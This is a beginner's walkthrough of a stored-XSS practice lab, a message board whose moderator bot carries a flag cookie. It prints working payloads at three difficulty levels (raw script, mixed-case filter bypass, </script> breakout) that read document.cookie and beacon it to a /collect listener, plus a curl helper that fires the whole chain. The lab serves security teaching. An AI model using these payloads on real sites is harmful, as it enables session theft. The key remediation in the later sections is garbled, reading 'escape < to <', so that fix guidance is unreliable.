# Lab 07 — Stored XSS · Beginner's Walkthrough

> **App:** "Chatter", a community message board. Anyone can post a public message; a
> **moderator** periodically opens the board to review the queue. Whatever a stored
> message renders as runs in the *moderator's* browser — so if the board doesn't encode
> stored text, your message becomes *code that runs as the moderator*.

---

## 1. The idea (in plain words)

**Cross-Site Scripting (XSS)** is when a site puts attacker input into a page **without
encoding it**, so the browser runs it as HTML/JavaScript.

**Stored** (a.k.a. *persistent*) XSS means the payload is **saved on the server** — in a
database, a comment table, a message board — and then served to **everyone who views
that page later**. Unlike *reflected* XSS (Lab 06), there is **no malicious link to
send**: you post once, it persists, and it detonates every time a victim loads the page.
That makes it more dangerous — a single stored payload can hit every viewer, including
admins.

**Analogy:** reflected XSS is shouting a command through a window that only the person
next to you hears once. Stored XSS is **graffiti on the office wall** — you spray it
once and *everyone who walks past* obeys it, including the manager.

**Why it matters here:** you can't see the flag yourself. It lives in a **moderator's
session cookie**. You post a booby-trapped message to the board; when a moderator opens
the moderation queue (Chatter has a "Summon Moderator" button), your stored script runs
in their browser, steals their cookie, and sends it to you.

---

## 2. The key technique

1. **Find the stored sink.** Post a marker message, then open the moderator's board view
   (`GET /board`) and **view source** — is your text encoded (`&lt;`) or raw (`<`)?
2. **Prove code execution** with `<script>…</script>` that persists.
3. **Weaponise:** instead of `alert(1)`, read `document.cookie` and **beacon** it to a
   listener you control — `/collect?c=…` — and read captured data back in the **Activity
   Monitor** tab (or `GET /api/collected`).
4. **Deliver:** you don't send a link. Post the payload, then hit **Summon Moderator**
   (`POST /api/review`). The moderator bot opens `/board` carrying its flag cookie.

The exfiltration payload used throughout (the moderator runs a real browser, so a `fetch`,
an `<img>` beacon, or `XMLHttpRequest` all work — we use `XMLHttpRequest`):

```js
var x=new XMLHttpRequest();
x.open('GET','/collect?c='+encodeURIComponent(document.cookie));
x.send();
```

---

## 3. Setup

- **Browser:** open the lab URL. The **Message Board** tab posts to `POST
  /api/comments`; the in-app feed is rendered by React, which auto-escapes, so it's just
  the chrome. The **real sink** is the server-rendered moderator page `GET /board` — open
  it via the "Open the moderator's board view ↗" link and **view source**.
- **Terminal:** everything is scriptable.
  ```bash
  URL=http://localhost:PORT       # your instance
  curl -s -X POST "$URL/api/comments" -H 'content-type: application/json' \
       --data '{"author":"me","message":"hello <b>world</b>"}'
  curl -s "$URL/board" | grep -i 'hello'      # is your <b> raw or &lt;b&gt;?
  ```
- **The flag** is the moderator's session cookie value (`flag=FLAG{…}`). You never see it
  directly — you steal it via the moderator's browser.

Helper to post a payload and fire the whole chain:

```bash
xss() {  # usage: xss '<payload>'
  curl -s -o /dev/null -X POST "$URL/api/comments" -H 'content-type: application/json' \
       --data "$(node -e 'process.stdout.write(JSON.stringify({author:"guest",message:process.argv[1]}))' "$1")"
  curl -s -o /dev/null -X POST "$URL/api/review" -H 'content-type: application/json' --data '{}'
  curl -s "$URL/api/collected" | grep -oE 'FLAG\{[^}]+\}' | head -1
}
```

---

## 4. LOW — raw storage, raw render

Your message is stored and rendered into the board with **no encoding at all**.

**Browser way.** On **Message Board**, post:
```
<script>var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()</script>
```
Open the board view and **view source**: your `<script>` sits in the HTML, unescaped.
Now go to **Summon Moderator → Request a review**, then open **Activity Monitor** — the
moderator's cookie (containing the flag) appears.

**Terminal way.**
```bash
xss "<script>var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()</script>"
# -> FLAG{...}
```

**What just happened.** The server saved your text and later wrote it verbatim into
HTML. The moderator's browser parsed `<script>` as a real script and ran it *with the
moderator's cookies*. `document.cookie` returned `flag=FLAG{…}` (the cookie isn't
`HttpOnly`), and your XHR shipped it to `/collect`.

**Lesson.** A stored value is still *untrusted output*. Encode it every time it's
rendered — storing it safely is not enough if you print it as raw HTML.

---

## 5. MEDIUM — a `<script>` blacklist (case-sensitive, bypassable)

Now the server strips `<script>` / `</script>` tags before rendering. A plain lowercase
`<script>` disappears (try it — Activity Monitor stays empty).

But the strip regex is **case-sensitive** — the developer forgot the `/i` flag, so it
only removes *lowercase* tags. HTML tag names are **case-insensitive**, so mixed case
runs just fine:

```
<ScRiPt> … </ScRiPt>
```

**Terminal way.**
```bash
xss "<ScRiPt>var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()</ScRiPt>"
# -> FLAG{...}
```

**What just happened.** The blacklist matched `<script` literally in lowercase and
ignored `<ScRiPt>`. The browser doesn't care about case, so the tag executed.

**Lesson.** Blacklists are a losing game — case, nesting (Lab 06's `<scr<script>ipt>`),
odd whitespace, alternate tags (`<img onerror>`, `<svg onload>`), and dozens of encodings
all slip past. **Encode, don't blacklist.**

---

## 6. HIGH — encoded body, but a forgotten `</script>` breakout

Someone finally HTML-encoded the message body: post `<b>x</b>` and view the board source —
it's now `&lt;b&gt;x&lt;/b&gt;`. Tag injection in the message list is **dead** (the
mixed-case trick from medium no longer works either).

But look at the bottom of the source. The board serialises the **latest** message into an
inline "live counter" script:

```html
<script>window.__CHATTER__ = {"count": 4, "latest": "YOUR_MESSAGE_HERE"};
```

Your message is dropped **raw** into that inline `<script>`. The trick isn't a JS-string
breakout (Lab 06's `";…//`) — it's simpler and deadlier: the **HTML parser** ends a
`<script>` block at the first `</script>` it sees, *regardless of JS syntax*. So put a
`</script>` in your message to close their script early, then open your own:

```
</script><script>var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()</script>
```

**Terminal way.**
```bash
xss "</script><script>var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()</script>"
# -> FLAG{...}
```

The rendered source becomes:
```html
<script>window.__CHATTER__ = {"count": 4, "latest": "</script><script>…your js…</script>"};
```
The parser closes the hydration `<script>` at your `</script>`, treats the leftover
`window.__CHATTER__ = {"count": 4, "latest": "` as a (broken, ignored) script, then runs
your `<script>` as a brand-new sibling element.

**What just happened.** "Encode the output" isn't one rule — it's **context-specific**.
HTML-encoding fixed the message *body*, but the value dropped into an inline `<script>`
needs a *different* encoding. Crucially, even `JSON.stringify(msg)` would **not** save
this: `JSON.stringify` doesn't escape `<` or `/`, so `</script>` survives and still closes
the tag. (Compare Lab 03's forgotten *legacy endpoint*, Lab 05's forgotten *job-title*
field, and Lab 06's forgotten *analytics* line — same "you fixed one sink" theme.)

**Lesson.** Data placed inside an inline `<script>` must have `<` (and ideally `/`)
escaped to `<` so it can never terminate the tag — on top of JSON-encoding the value.
Better: don't inline server data into scripts at all; ship it via a `data-` attribute or a
same-origin JSON fetch and let the framework encode it.

---

## 7. IMPOSSIBLE — why it can't be solved

The secure build does **all** of the following, so there's nothing to detonate:

1. **Contextual output encoding everywhere.** The message body is HTML-entity-encoded and
   the hydration value is serialised with `JSON.stringify(msg)` **plus** `<` escaped to
   `<` — so `</script>` can't close the tag. No context reflects your input as code.
   This alone kills the bug.
2. **A strict Content-Security-Policy** (`script-src 'self'; connect-src 'self'; …`).
   Even if an encoding were missed, the browser would refuse to run inline/injected
   scripts and block off-origin beacons. Defense-in-depth.
3. **`HttpOnly` on the session cookie.** Now `document.cookie` can't read the flag from
   JavaScript at all — so cookie theft fails even if script somehow ran.

Try any earlier payload against impossible: the Activity Monitor stays empty.

**The real lesson of the whole lab:** medium and high *still leaked* despite "a filter"
and "encoding the obvious spot." Stored XSS is fixed by **encoding every output for its
exact context, every time you render** (ideally via a framework that does it for you —
React's `{value}`, auto-escaping templates). CSP and `HttpOnly` are seatbelts, not the
fix.

---

## 8. Glossary

- **Stored / persistent XSS** — payload is saved server-side and served to everyone who
  later views the page; no malicious link required.
- **Reflected XSS** — payload arrives in the request and is echoed into the immediate
  response; delivered as a malicious link (see Lab 06).
- **Sink** — the place attacker input reaches a dangerous context (here, the
  server-rendered `/board` HTML).
- **Output encoding / escaping** — converting `< > " ' &` into harmless entities so the
  browser treats input as text, not markup/code. Must match the **context**.
- **Context** — where the data lands: HTML body, HTML attribute, **inline `<script>`**,
  URL, CSS. Each needs different encoding.
- **`</script>` breakout** — because the HTML parser ends a script at the literal
  `</script>`, any unescaped `</script>` inside inline script data can close the tag and
  inject a new one. `JSON.stringify` does **not** prevent this; escaping `<`→`<` does.
- **Beacon / exfiltration** — sending stolen data out via a request you can read
  (`/collect?c=…` here).
- **`HttpOnly`** — a cookie flag that hides the cookie from `document.cookie` (JS).
- **CSP (Content-Security-Policy)** — a response header restricting what scripts/origins
  the browser will run/contact; blunts XSS even when a bug slips through.
